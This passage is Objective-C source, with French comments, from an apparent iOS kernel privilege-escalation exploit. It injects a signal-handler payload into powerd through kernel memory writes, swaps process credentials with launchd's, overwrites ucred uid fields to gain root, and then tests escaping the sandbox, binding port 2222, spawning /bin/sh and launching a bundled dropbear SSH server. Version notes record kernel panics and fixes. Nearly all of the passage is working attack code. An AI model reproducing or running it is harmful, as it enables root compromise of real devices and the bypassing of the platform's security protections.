                uint32_t bit = 1U << 30;
                int delivered = 0;
                uint64_t w550 = 0, sigw2[2] = {0, 0};
                int have550 = 0, haveSigw = 0;
                // v202 : passe a NO si l'armement est incomplet, ce qui
                // saute la boucle de reveil (sinon le poll lirait un
                // siglist deja remis a zero et conclurait a une livraison).
                BOOL canInject = YES;

                // ---------- 4) armement du fil retenu ----------
                if (inject && bU != 0 && safe(bNeon)) {
                    uint64_t actAddr = dp + 0x190 + 31 * 8;
                    uint64_t trampAddr = dp + 0x190 + 0x100 + 31 * 8;
                    void *ex = dlsym(RTLD_DEFAULT, "_exit");
                    uint64_t exitAddr = ((uint64_t)(uintptr_t)ex) &
                        0x7fffffffffULL;
                    void *sy = dlsym(RTLD_DEFAULT, "abort");
                    uint64_t systemAddr = ((uint64_t)(uintptr_t)sy) &
                        0x7fffffffffULL;
                    // v205 : plus de lecture de slide.  Les deux slides sont
                    // egaux (mesure v194 et v203), donc l'adresse locale de
                    // creat est valable telle quelle dans powerd.
                    uint64_t mySlide = 0, tgSlide = 0;
                    int s1 = rK(p + 0x768 + 0x644, &mySlide, 8);
                    int s2 = rK(dp + 0x768 + 0x644, &tgSlide, 8);
                    b1bOps += 2;
                    uint64_t targetSystem = systemAddr;
                    b1bOps += 2;
                    if (s1 == KRWStatusOK && s2 == KRWStatusOK &&
                        mySlide != 0 && tgSlide != 0 && mySlide != tgSlide) {
                        targetSystem = systemAddr - mySlide + tgSlide;
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_SYMS system=%#llx cible=%#llx _exit=%#llx "
                        @"slide=%#llx/%#llx", systemAddr, targetSystem,
                        exitAddr, mySlide, tgSlide]];

                    // on rend la capacite ANE AVANT la charge utile
                    int qst0 = krw_transport_quiesce(8000);
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_QUIESCE0 status=%d ops=%d", qst0, b1bOps]];

                    int wTramp0 = wF2B(trampAddr, targetSystem);
                    b1bOps++;
                    char cmd[200] = {0};
                    snprintf(cmd, sizeof(cmd), "%s",
                             deliveredPath.fileSystemRepresentation);
                    size_t cmdLen = strlen(cmd);
                    int nq = (int)((cmdLen + 1 + 7) / 8);
                    if (nq > 25) nq = 25;
                    uint64_t payload[25];
                    memset(payload, 0, sizeof(payload));
                    memcpy(payload, cmd, cmdLen);
                    int nW = 0;
                    for (int k = 0; k < nq; k++) {
                        if (wF2B(bNeon + 16 + (uint64_t)k * 8, payload[k]) ==
                            KRWStatusOK) {
                            nW++;
                        }
                        b1bOps++;
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_PAYLOAD ecrits=%d/%d frameSP=%#llx charge=%#llx "
                        @"ops=%d", nW, nq, frameSP, payloadAddr, b1bOps]];
                    int qst = krw_transport_quiesce(3000);
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_QUIESCE status=%d ops=%d", qst, b1bOps]];

                    // PAS d'ecriture de lr : le hash JOP de l'etat
                    // sauvegarde couvre x16/x17/pc/lr/cpsr, et le
                    // modifier fait paniquer le noyau a la livraison
                    // (mesure du 31/12 06:10:53).
                    int wAct = wF2B(actAddr, payloadAddr);
                    b1bOps += 2;
                    // v205 : p_sigmask et p_sigignore valent 0 chez powerd
                    // (mesure v166/v168) ; on ne les ecrit plus.
                    uint64_t w548 = 0;
                    rK(dp + 0x550, &w550, sizeof(w550));
                    have550 = 1;
                    b1bOps += 2;
                    // (ecriture de p_sigmask / p_sigignore supprimee)
                    // v205
                    wF2B(dp + 0x550, w550 | (uint64_t)bit);
                    b1bOps += 2;
                    rK(bU + 0xf0, sigw2, sizeof(sigw2));
                    haveSigw = 1;
                    b1bOps++;
                    wF2B(bU + 0xf0, sigw2[0] | ((uint64_t)bit << 32));
                    wF2B(bU + 0xf8, sigw2[1] & ~((uint64_t)bit << 32));
                    b1bOps += 2;
                    uint64_t astBase = 0;
                    int astOk = rK(bTh + 0x430, &astBase, sizeof(astBase));
                    b1bOps++;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_ACT tramp=%d act=%d ast=%d astBase=%#llx ops=%d",
                        wTramp0, wAct, astOk, astBase, b1bOps]];
                    // armement incomplet : on nettoie tout de suite.  Un
                    // ps_sigact/ps_trampact pose sans charge utile ferait
                    // v217 : second fil supprime.  L'ANE s'epuise vers 30
                    // operations et l'enumeration de trois fils en coute 29.
        //
        // v218 : v217b tentative 1 a livre (livre=1 a t=15 s) mais le temoin
        // /private/var/tmp/T n'a pas ete cree.  Deux causes possibles :
        // l'adresse du trampoline (les lectures de slide ont ete supprimees en
        // v205, donc on ne verifie plus que le cache partage est a la meme
        // adresse dans la cible), ou un refus d'ecriture de notifyd.  On
        // reactive les lectures : 2 operations, et c'est le controle le plus
        // discriminant.
                    // Un seul fil arme, arret au premier eligible.
                    // appeler system() avec une chaine invalide.
                    if (nW < nq || wTramp0 != KRWStatusOK ||
                        wAct != KRWStatusOK) {
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S39_ABORT armement incomplet "
                            @"(payload=%d/%d tramp=%d act=%d) -> nettoyage",
                            nW, nq, wTramp0, wAct]];
                        wF2B(actAddr, 0);
                        wF2B(trampAddr, 0);
                        if (have550) {
                            wF2B(dp + 0x550, w550);
                        }
                        if (haveSigw) {
                            wF2B(bU + 0xf0, sigw2[0]);
                        }
                        b1bOps += 4;
                        canInject = NO;
                    }
                } else if (inject) {
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_NO_THREAD aucun fil eligible "
                        @"(fils=%d sigsuspend=%d)", nThreads, nSigsuspend]];
                }

                // ---------- 5) le reveil ----------
                static const char *const wakeNames[] = {
                    "com.apple.system.powerstate",
                    "com.apple.system.lowpowermode",
                    "com.apple.iokit.hid.displayStatus",
                    "com.apple.system.clock_set",
                    "com.apple.system.timezone",
                    "com.apple.system.config.network_change",
                    "com.apple.Terminus.wake",
                };
                const unsigned wakeCount =
                    sizeof(wakeNames) / sizeof(wakeNames[0]);
                unsigned wakeIndex = 0, wakePosts = 0;
                uint32_t firstNotify = notify_post(wakeNames[0]);
                wakePosts++;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_WAKE premier notify_post=%u noms=%u", firstNotify,
                    wakeCount]];
                dispatch_async(dispatch_get_global_queue(
                    QOS_CLASS_DEFAULT, 0), ^{
                    void *h = dlopen("/System/Library/Frameworks/"
                        "SystemConfiguration.framework/SystemConfiguration",
                        RTLD_NOW | RTLD_LOCAL);
                    if (!h) return;
                    typedef void *(*CreateFn)(CFAllocatorRef, CFStringRef,
                                             void *, void *);
                    typedef CFPropertyListRef (*CopyFn)(void *, CFStringRef);
                    CreateFn create = (CreateFn)dlsym(h, "SCDynamicStoreCreate");
                    CopyFn copy = (CopyFn)dlsym(h, "SCDynamicStoreCopyValue");
                    if (!create || !copy) return;
                    for (int i = 0; i < 60; i++) {
                        void *store = create(NULL,
                            CFSTR("com.apple.Terminus.wake"), NULL, NULL);
                        if (store) {
                            CFPropertyListRef v = copy(store,
                                CFSTR("State:/Network/Global/IPv4"));
                            if (v) CFRelease(v);
                            CFRelease(store);
                        }
                        usleep(500000);
                    }
                });

                uint64_t astBase = 0;
                int astOk = 0;
                if (bU != 0 && safe(bTh + 0x430)) {
                    astOk = rK(bTh + 0x430, &astBase, sizeof(astBase));
                    b1bOps++;
                }
                CFAbsoluteTime tWake = CFAbsoluteTimeGetCurrent();
                int nextPoll = 0;
                while (canInject &&
                       CFAbsoluteTimeGetCurrent() - tWake < 60.0) {
                    // v213 : un VRAI message vers powerd.  Les notifications
                    // n'atteignent pas son fil (v212 : 25 postes, 0 livraison,
                    // et 400 s d'attente n'y changent rien) ; il dort dans
                    // kevent64 et ne se reveille que sur un evenement de sa
                    // kqueue.  IOPMAssertionCreateWithName lui en envoie un.
                    //
                    // L'import de IOPMLib.h casse ScanDependencies (comme
                    // libproc.h) : on charge donc le framework par dlopen et on
                    // resout les symboles par dlsym.
                    {
                        static void *ioKit = NULL;
                        static int (*fnCreate)(CFStringRef, int,
                                              CFStringRef, uint32_t *) = NULL;
                        static int (*fnRelease)(uint32_t) = NULL;
                        if (!ioKit) {
                            ioKit = dlopen("/System/Library/Frameworks/"
                                "IOKit.framework/IOKit", RTLD_NOW | RTLD_LOCAL);
                            if (ioKit) {
                                fnCreate = (int (*)(CFStringRef, int,
                                    CFStringRef, uint32_t *))
                                    dlsym(ioKit, "IOPMAssertionCreateWithName");
                                fnRelease = (int (*)(uint32_t))
                                    dlsym(ioKit, "IOPMAssertionRelease");
                            }
                        }
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S39_IOPM_SYM ioKit=%d create=%d "
                            @"release=%d", (ioKit != NULL) ? 1 : 0,
                            (fnCreate != NULL) ? 1 : 0,
                            (fnRelease != NULL) ? 1 : 0]];
                        if (fnCreate && fnRelease) {
                            uint32_t aid = 0;
                            int ar = fnCreate(CFSTR("NoIdleSleep"), 255,
                                             CFSTR("terminus"), &aid);
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S39_IOPM rc=%d aid=%u", ar, aid]];
                            if (ar == 0) {
                                fnRelease(aid);
                            }
                        }
                    }
                    notify_post(wakeNames[wakeIndex++ % wakeCount]);
                    wakePosts++;
                    usleep(200000);
                    double elapsed = CFAbsoluteTimeGetCurrent() - tWake;
                    if (elapsed < (nextPoll + 1) * 3.0) continue;
                    nextPoll++;
                    // v206 : l'AST n'est plus repose ici.  Le fil peut
                    // avoir ete libere apres la livraison, et ecrire
                    // dans un element libere fait paniquer la zone
                    // (mesure du 31/12 06:53:33).  On lit d'abord.
                    // wF2B(bTh + 0x430, astBase | (0x80ULL << 32));
                    // b1bOps++;
                    // } (accolade de l'ancien if, neutralisee)
                    uint64_t chk = 0;
                    uint32_t sl = 0;
                    int livre = 0;
                    if (bU != 0 && safe(bU + 0xf0) &&
                        rK(bU + 0xf0, &chk, sizeof(chk)) == KRWStatusOK) {
                        b1bOps++;
                        sl = (uint32_t)((chk >> 32) & 0xffffffffULL);
                        livre = (sl & bit) ? 0 : 1;
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_WAIT t=%.0f s posts=%u siglist=%#x livre=%d "
                        @"ops=%d", elapsed, wakePosts, sl, livre, b1bOps]];
                    if (livre) { delivered = 1; break; }
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_WAKE_FIN posts=%u livre=%d", wakePosts, delivered]];
                usleep(6000000);

                // ---------- 6) nettoyage : seulement si livre ----------
                if (inject && delivered) {
                    // v206 : pas de nettoyage.  Le fil est libere apres la
                    // livraison ; ecrire dans son uthread fait paniquer.
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_CLEAN livre=1 — aucun nettoyage "
                        @"(fil libere) ops=%d", b1bOps]];
                    // (nettoyage supprime)
                    // (nettoyage supprime)
                    if (have550) {
                    // (nettoyage supprime)
                    }
                    if (haveSigw) {
                    // (nettoyage supprime)
                    }
                    // (nettoyage supprime)
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_CLEAN livre=1 ops=%d", b1bOps]];
                } else if (inject) {
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_LAISSE_ARME livre=0 — le signal reste arme "
                        @"dans %d", targetPid]];
                }

                // ---------- 7) le port 2222 ----------
                {
                    int s = socket(AF_INET, SOCK_STREAM, 0);
                    struct sockaddr_in sa;
                    memset(&sa, 0, sizeof(sa));
                    sa.sin_len = sizeof(sa);
                    sa.sin_family = AF_INET;
                    sa.sin_port = htons(2222);
                    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
                    int c = (s >= 0)
                        ? connect(s, (struct sockaddr *)&sa, sizeof(sa)) : -1;
                    int e = errno;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_PORT2222 rc=%d errno=%d", c, e]];
                    if (s >= 0) close(s);
                }

                // ---------- 8) la preuve ----------
                {
                    int ex = access(
                        deliveredPath.fileSystemRepresentation, F_OK);
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_DELIVERED present=%d errno=%d "
                        @"chemin=%@", (ex == 0) ? 1 : 0, errno,
                        deliveredPath]];
                }
                NSString *content = nil;
                if (proofPath) {
                    content = [NSString stringWithContentsOfFile:proofPath
                                                       encoding:NSUTF8StringEncoding
                                                          error:nil];
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_PROOF present=%d contenu=%@", content ? 1 : 0,
                    content ?: @"(absent)"]];
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S39_RESULT ops=%d budget=%d", b1bOps, B1B_BUDGET]];
        }
    b1b_done:;
    } else {
        [self writeRunLog:@"B1b_SYNC SKIP no proc/ucred or no f2b"];
    }
    [self append:[NSString stringWithFormat:
        @"B1b v202: space=%#llx tbl=%#llx free=%d ltPort=%#llx ops=%d",
        ipcSpace, ipcTable, freeIdx, launchdPort, b1bOps]];

    // B2: Choose escalation target (kernel_task PID 0 preferred, launchd PID 1 fallback)
    uint64_t targetProcRo = 0;
    NSString *targetName = @"none";
    if ([self chainLooksLikeKernelPointer:kernelProcRo] && kernelUID == 0) {
        targetProcRo = kernelProcRo;
        targetName = @"kernel_task(0)";
    } else if ([self chainLooksLikeKernelPointer:launchdProcRo] &&
               [self chainLooksLikeKernelPointer:launchdUcred]) {
        // v89: skip uid re-read — launchd is ALWAYS uid=0 (confirmed v85, v88).
        // Saves ~2 ANE ops for the B3 escalation write.
        targetProcRo = launchdProcRo;
        targetName = @"launchd(1)";
    }
    fprintf(stderr, "INTEGRAL B2: target=%s procRo=%llx\n",
        [targetName UTF8String], (unsigned long long)targetProcRo);
    [self append:[NSString stringWithFormat:
        @"B2 target=%@ target_proc_ro=%#llx writeTestOK=%d",
        targetName, targetProcRo, writeTestOK ? 1 : 0]];
    // v91: synchronous log write — no ANE ops between A5 and B3 means the
    // main queue never pumps, so dispatch_async append: blocks stay queued.
    // writeRunLog: bypasses the queue and fsyncs directly.
    [self writeRunLog:[NSString stringWithFormat:
        @"B2_SYNC target=%@ proc_ro=%#llx writeOK=%d heapOK=%d",
        targetName, targetProcRo, writeTestOK ? 1 : 0, heapWriteOK ? 1 : 0]];

    // v65: no bulk session to end — kread64 path, no KBULK

    // v95: B3 SKIPPED — no escalation write this run.
    // Purpose: measure granularity only. Avoids device reboot.
    int writeStatus = KRWStatusInvalidArgument;
    BOOL socketActive = krw_is_socket_carrier_active();
    BOOL f2bReady = krw_is_f2b_available();
    [self writeRunLog:@"B3_SYNC SKIP v103 (escalation in B1b)"];
    [self append:@"B3 SKIP (v103: escalation in B1b)"];

    // v97: B3b SKIPPED — proc_ro is ZONE_RO (confirmed: v96 B3b killed device,
    // plus XNU source shows proc_ro is in a read-only zone like ucred).
    [self writeRunLog:@"B3b_SYNC SKIP v103 — proc_ro is ZONE_RO (v96+v98 deaths)"];
    [self append:@"B3b SKIP (v103: proc_ro ZONE_RO, v96+v98 deaths)"];

    [self append:[NSString stringWithFormat:
        @"=== PHASE B COMPLETE === escalated=%d", escalated ? 1 : 0]];

    // ============================================================
    // PHASE C — capabilities (after escalation, or still as mobile)
    // ============================================================
    fprintf(stderr, "INTEGRAL: === PHASE C === capabilities (uid=%u)\n",
        (uint32_t)getuid());
    [self append:[NSString stringWithFormat:
        @"=== PHASE C: capabilities (uid=%u) ===", (uint32_t)getuid()]];

    // C1: File writes outside container
    NSArray<NSString *> *paths = @[
        @"/private/var/mobile/krw_cap.txt",
        @"/private/var/tmp/krw_cap.txt",
        @"/private/var/mobile/Media/krw_cap.txt",
        @"/private/var/mobile/Library/krw_cap.txt",
        @"/private/var/db/krw_cap.txt",
        @"/usr/local/krw_cap.txt",
    ];
    for (NSString *path in paths) {
        int fd = open(path.fileSystemRepresentation,
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        int err = errno;
        fprintf(stderr, "INTEGRAL C1: write %s fd=%d errno=%d\n",
            path.fileSystemRepresentation, fd, err);
        [self append:[NSString stringWithFormat:
            @"C1 write %@ fd=%d errno=%d", path, fd, err]];
        if (fd >= 0) {
            close(fd);
            unlink(path.fileSystemRepresentation);
        }
    }

    // C2: bind() on 127.0.0.1:2222 and 0.0.0.0:2222
    int sock1 = socket(AF_INET, SOCK_STREAM, 0);
    if (sock1 >= 0) {
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_len = sizeof(addr);
        addr.sin_family = AF_INET;
        addr.sin_port = htons(2222);
        addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        int b1 = bind(sock1, (struct sockaddr *)&addr, sizeof(addr));
        int e1 = errno;
        fprintf(stderr, "INTEGRAL C2: bind 127.0.0.1:2222 rc=%d errno=%d\n", b1, e1);
        [self append:[NSString stringWithFormat:
            @"C2 bind 127.0.0.1:2222 rc=%d errno=%d", b1, e1]];
        if (b1 == 0) {
            int l1 = listen(sock1, 4);
            [self append:[NSString stringWithFormat:
                @"C2 listen rc=%d errno=%d", l1, errno]];
        }
        close(sock1);
    }
    int sock2 = socket(AF_INET, SOCK_STREAM, 0);
    if (sock2 >= 0) {
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_len = sizeof(addr);
        addr.sin_family = AF_INET;
        addr.sin_port = htons(2222);
        addr.sin_addr.s_addr = htonl(INADDR_ANY);
        int b2 = bind(sock2, (struct sockaddr *)&addr, sizeof(addr));
        int e2 = errno;
        fprintf(stderr, "INTEGRAL C2: bind 0.0.0.0:2222 rc=%d errno=%d\n", b2, e2);
        [self append:[NSString stringWithFormat:
            @"C2 bind 0.0.0.0:2222 rc=%d errno=%d", b2, e2]];
        close(sock2);
    }

    // C3: posix_spawn /bin/sh -c "id" with captured output
    {
        int pipefd[2];
        if (pipe(pipefd) == 0) {
            posix_spawn_file_actions_t actions;
            posix_spawn_file_actions_init(&actions);
            posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDOUT_FILENO);
            posix_spawn_file_actions_adddup2(&actions, pipefd[1], STDERR_FILENO);
            posix_spawn_file_actions_addclose(&actions, pipefd[0]);

            char *argv[] = {"/bin/sh", "-c", "id", NULL};
            char *envp[] = {NULL};
            pid_t child = 0;
            int spawnErr = posix_spawn(&child, "/bin/sh", &actions, NULL, argv, envp);
            posix_spawn_file_actions_destroy(&actions);
            close(pipefd[1]);

            char buf[512];
            memset(buf, 0, sizeof(buf));
            ssize_t nr = 0;
            if (spawnErr == 0) {
                nr = read(pipefd[0], buf, sizeof(buf) - 1);
                int wstatus = 0;
                waitpid(child, &wstatus, 0);
                fprintf(stderr, "INTEGRAL C3: spawn ok pid=%d nr=%zd exit=%d output=[%s]\n",
                    child, nr, WEXITSTATUS(wstatus), buf);
                [self append:[NSString stringWithFormat:
                    @"C3 posix_spawn /bin/sh ok pid=%d exit=%d output=[%s]",
                    child, WEXITSTATUS(wstatus), buf]];
            } else {
                fprintf(stderr, "INTEGRAL C3: spawn FAIL errno=%d\n", spawnErr);
                [self append:[NSString stringWithFormat:
                    @"C3 posix_spawn FAIL errno=%d", spawnErr]];
            }
            close(pipefd[0]);
        }
    }

    // C4: Try dropbear from bundle
    if (dropbearBundle || dropbearAux) {
        NSString *dbPath = dropbearAux ?: dropbearBundle;
        int dbExec = access(dbPath.fileSystemRepresentation, X_OK);
        fprintf(stderr, "INTEGRAL C4: dropbear=%s exec=%d\n",
            dbPath.UTF8String, dbExec == 0);
        [self append:[NSString stringWithFormat:
            @"C4 dropbear %@ exec=%d", dbPath, dbExec == 0 ? 1 : 0]];
    } else {
        [self append:@"C4 dropbear NOT in bundle"];
    }

    // C5: mobileprovision check
    NSString *profile = [[NSBundle mainBundle]
        pathForResource:@"embedded" ofType:@"mobileprovision"];
    [self append:[NSString stringWithFormat:@"C5 mobileprovision=%@",
        profile ? @"present" : @"absent"]];

    [self append:[NSString stringWithFormat:
        @"=== PHASE C COMPLETE === uid=%u", (uint32_t)getuid()]];

    // ============================================================
    // PHASE D — risky fallback (only if B3 failed)
    // ============================================================
    if (!escalated && [self chainLooksLikeKernelPointer:launchdProcRo] &&
        [self chainLooksLikeKernelPointer:myProcRo] && p) {
        fprintf(stderr, "INTEGRAL: === PHASE D === launchd p_ro swap fallback\n");
        [self append:@"=== PHASE D: launchd p_ro swap fallback ==="];

        BOOL d1Heap = ((p + 0x18) >> 32) != (scratch >> 32);
        if (d1Heap && !socketActive) {
            [self append:[NSString stringWithFormat:
                @"D1 BLOCKED proc+0x18=%#llx is HEAP, socket carrier INACTIVE",
                p + 0x18]];
            [self append:@"=== PHASE D COMPLETE === escalated=0 (blocked by H18)"];
        } else {

        uint64_t savedProcRo = myProcRo;
        fprintf(stderr, "INTEGRAL D1: SWAP proc+0x18 (%llx): %llx -> %llx (launchd)\n",
            (unsigned long long)(p + 0x18),
            (unsigned long long)myProcRo, (unsigned long long)launchdProcRo);
        [self append:[NSString stringWithFormat:
            @"D1 SWAP proc=%#llx +0x18: %#llx -> %#llx (launchd proc_ro)",
            p, myProcRo, launchdProcRo]];
        int swapStatus;
        if (socketActive) {
            swapStatus = krw_kwritebuf(p + 0x18, &launchdProcRo,
                                       sizeof(launchdProcRo));
        } else {
            swapStatus = krw_kwrite64_exact(p + 0x18, launchdProcRo);
        }
        fprintf(stderr, "INTEGRAL D1: swap status=%d\n", swapStatus);
        [self append:[NSString stringWithFormat:@"D1 swap status=%d error=%@",
            swapStatus,
            swapStatus == KRWStatusOK ? @"none" : krw_last_error()]];

        if (swapStatus == KRWStatusOK) {
            uint32_t dUID = (uint32_t)getuid();
            uint32_t dEUID = (uint32_t)geteuid();
            uint32_t dGID = (uint32_t)getgid();
            escalated = (dUID == 0);
            fprintf(stderr, "INTEGRAL D1: RESULT uid=%u euid=%u gid=%u root=%d\n",
                dUID, dEUID, dGID, escalated ? 1 : 0);
            [self append:[NSString stringWithFormat:
                @"D1 uid=%u euid=%u gid=%u ROOT=%d", dUID, dEUID, dGID,
                escalated ? 1 : 0]];

            if (escalated) {
                [self append:@"D1 ROOT via launchd swap — running C again"];
                // Re-run capability matrix with root
                for (NSString *path in paths) {
                    int fd = open(path.fileSystemRepresentation,
                                  O_CREAT | O_WRONLY | O_TRUNC, 0644);
                    int err = errno;
                    [self append:[NSString stringWithFormat:
                        @"D-C1 write %@ fd=%d errno=%d", path, fd, err]];
                    if (fd >= 0) { close(fd); unlink(path.fileSystemRepresentation); }
                }
            }

            if (!escalated) {
                fprintf(stderr, "INTEGRAL D2: RESTORE proc+0x18 -> %llx\n",
                    (unsigned long long)savedProcRo);
                [self append:[NSString stringWithFormat:
                    @"D2 RESTORE proc+0x18 -> %#llx", savedProcRo]];
                int restoreStatus;
                if (socketActive) {
                    restoreStatus = krw_kwritebuf(p + 0x18, &savedProcRo,
                                                  sizeof(savedProcRo));
                } else {
                    restoreStatus = krw_kwrite64_exact(p + 0x18, savedProcRo);
                }
                [self append:[NSString stringWithFormat:
                    @"D2 restore status=%d", restoreStatus]];
            }
        }
        [self append:[NSString stringWithFormat:
            @"=== PHASE D COMPLETE === escalated=%d", escalated ? 1 : 0]];
        } // end of else (d1Heap && !socketActive)
    } else if (escalated) {
        [self append:@"=== PHASE D SKIP (already root) ==="];
    } else {
        [self append:@"=== PHASE D SKIP (no valid fallback target) ==="];
    }

    // ============================================================
    // FINAL SUMMARY
    // ============================================================
    uint32_t finalUID = (uint32_t)getuid();
    uint32_t finalEUID = (uint32_t)geteuid();
    uint32_t finalGID = (uint32_t)getgid();
    fprintf(stderr, "INTEGRAL: FINAL uid=%u euid=%u gid=%u root=%d\n",
        finalUID, finalEUID, finalGID, finalUID == 0 ? 1 : 0);
    [self append:[NSString stringWithFormat:
        @"=== FINAL uid=%u euid=%u gid=%u ROOT=%d ===",
        finalUID, finalEUID, finalGID, finalUID == 0 ? 1 : 0]];

    // v68: end the KBULK session kept alive from krw_init.
    krw_kread_bulk_session_end();

    return finalUID == 0 ? KRWStatusOK : KRWStatusVerificationFailed;
}

- (int)runWriteTestProbe
{
    KRWInfo info = krw_info();
    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"WRITE bulk session begin failed: %@", krw_last_error()]];
        return status;
    }

    uint32_t currentUID = (uint32_t)getuid();
    uint32_t currentEUID = (uint32_t)geteuid();

    // ---- 1. Chaine (lecture seule) ----
    uint64_t c = 0, t = 0, p = 0, thread = 0, tro = 0, credential = 0;
    BOOL resolved = [self chainResolveFull:getpid() c:&c t:&t p:&p
                                    thread:&thread tro:&tro
                               credential:&credential];
    [self append:[NSString stringWithFormat:
        @"WRITE chain ok=%d C=%#llx T=%#llx P=%#llx thread=%#llx tro=%#llx "
        @"credential=%#llx uid=%u",
        resolved ? 1 : 0, c, t, p, thread, tro, credential, currentUID]];

    uint64_t rootC = 0, rootT = 0, rootP = 0, rootThread = 0, rootTro = 0;
    uint64_t rootCredential = 0;
    BOOL rootResolved = [self chainResolveFull:1 c:&rootC t:&rootT p:&rootP
                                        thread:&rootThread tro:&rootTro
                                   credential:&rootCredential];
    [self append:[NSString stringWithFormat:
        @"WRITE root chain ok=%d P=%#llx tro=%#llx credential=%#llx",
        rootResolved ? 1 : 0, rootP, rootTro, rootCredential]];

    // ---- 2. Credential du processus : proc+0x18 -> p_ro -> p_ro+0x30 ----
    uint64_t procRo = 0;
    int sProcRo = p ? krw_kreadbuf(p + 0x18, &procRo, sizeof(procRo))
                    : KRWStatusInvalidArgument;
    [self append:[NSString stringWithFormat:
        @"WRITE proc P=%#llx P+0x18=%#llx status=%d", p, procRo, sProcRo]];
    uint64_t procCredential = 0;
    if ([self chainLooksLikeKernelPointer:procRo]) {
        int sProcCred = krw_kreadbuf(procRo + 0x30, &procCredential,
                                     sizeof(procCredential));
        [self append:[NSString stringWithFormat:
            @"WRITE proc_ro=%#llx proc_ro+0x30=%#llx status=%d", procRo,
            procCredential, sProcCred]];
    }

    // ---- 3. Fenetre du credential (12 mots) ----
    uint8_t window[0x60];
    memset(window, 0, sizeof(window));
    int windowStatus = KRWStatusInvalidArgument;
    if ([self chainLooksLikeKernelPointer:procCredential]) {
        windowStatus = krw_kreadbuf(procCredential, window, sizeof(window));
        [self append:[NSString stringWithFormat:
            @"WRITE ucred window base=%#llx status=%d", procCredential,
            windowStatus]];
        for (unsigned off = 0; off + 8 <= sizeof(window); off += 8) {
            uint64_t word = 0;
            memcpy(&word, window + off, 8);
            [self append:[NSString stringWithFormat:
                @"WRITE ucred+%#x = %#llx (low=%u high=%u)", off, word,
                (uint32_t)(word & 0xffffffffULL), (uint32_t)(word >> 32)]];
        }
    }

    // ---- 4. Balayage du struct proc : ou sont les champs d'identite ? ----
    if (p) {
        uint8_t procBytes[0x400];
        memset(procBytes, 0, sizeof(procBytes));
        int procStatus = krw_kreadbuf(p, procBytes, sizeof(procBytes));
        [self append:[NSString stringWithFormat:
            @"WRITE proc dump status=%d size=%#zx", procStatus,
            sizeof(procBytes)]];
        for (unsigned off = 0; off + 4 <= sizeof(procBytes); off += 4) {
            uint32_t word = 0;
            memcpy(&word, procBytes + off, 4);
            if (word == currentUID) {
                [self append:[NSString stringWithFormat:
                    @"WRITE proc uid32 at +%#x", off]];
            }
        }
    }

    // ---- 5. Test du store exact ----
    uint64_t scratch = info.reversibleScratchBase;
    size_t scratchSize = info.reversibleScratchSize;
    [self append:[NSString stringWithFormat:
        @"WRITE scratch base=%#llx size=%#zx capabilities=%#llx", scratch,
        scratchSize, info.capabilities]];
    if (!scratch || scratchSize < 0x40) {
        [self append:@"WRITE aborted: pas de scratch reversible"];
        krw_kread_bulk_session_end();
        return KRWStatusInvalidArgument;
    }

    uint64_t target = scratch;
    uint64_t original = 0;
    int readStatus = krw_kreadbuf(target, &original, sizeof(original));
    [self append:[NSString stringWithFormat:
        @"WRITE target=%#llx baseline=%#llx read=%d", target, original,
        readStatus]];
    if (readStatus != KRWStatusOK) {
        krw_kread_bulk_session_end();
        return KRWStatusVerificationFailed;
    }

    const uint64_t pattern = UINT64_C(0x1122334455667788);
    uint64_t back = 0;
    int writeStatus = krw_kwrite64_observed(target, pattern);
    back = 0;
    krw_kreadbuf(target, &back, sizeof(back));
    [self append:[NSString stringWithFormat:
        @"WRITE TEST pattern status=%d back=%#llx match=%d", writeStatus, back,
        back == pattern ? 1 : 0]];

    int maxStatus = krw_kmax64(target, pattern);
    back = 0;
    krw_kreadbuf(target, &back, sizeof(back));
    [self append:[NSString stringWithFormat:
        @"WRITE TEST max status=%d back=%#llx match=%d", maxStatus, back,
        back == pattern ? 1 : 0]];

    BOOL exactWorks = (writeStatus == KRWStatusOK) &&
        (maxStatus == KRWStatusOK);
    [self append:[NSString stringWithFormat:
        @"WRITE TEST summary exact=%d max=%d", exactWorks ? 1 : 0,
        maxStatus == KRWStatusOK ? 1 : 0]];
    if (!exactWorks) {
        [self append:@"WRITE aborted: store exact non fiable, pas d'escalade"];
        krw_kread_bulk_session_end();
        return KRWStatusVerificationFailed;
    }

    // ---- 6. Escalade : ecrire (euid << 32) | 0 dans l'ucred du processus ----
    uint32_t newUID = currentUID;
    unsigned attempts = 0;
    unsigned candidates = 0;
    if (windowStatus == KRWStatusOK &&
        [self chainLooksLikeKernelPointer:procCredential]) {
        for (unsigned off = 0; off + 8 <= sizeof(window) && attempts < 4;
             off += 8) {
            uint64_t word = 0;
            memcpy(&word, window + off, 8);
            uint32_t low = (uint32_t)(word & 0xffffffffULL);
            if (low != currentUID) continue;
            ++candidates;
            uint64_t wanted = word & UINT64_C(0xffffffff00000000);
            if (wanted == 0) wanted = UINT64_C(0xffffffff00000000);
            uint64_t address = procCredential + (uint64_t)off;
            [self append:[NSString stringWithFormat:
                @"WRITE ESCALATION try=%u address=%#llx word=%#llx wanted=%#llx",
                attempts, address, word, wanted]];
            int escalateStatus = krw_kwrite64_observed(address, wanted);
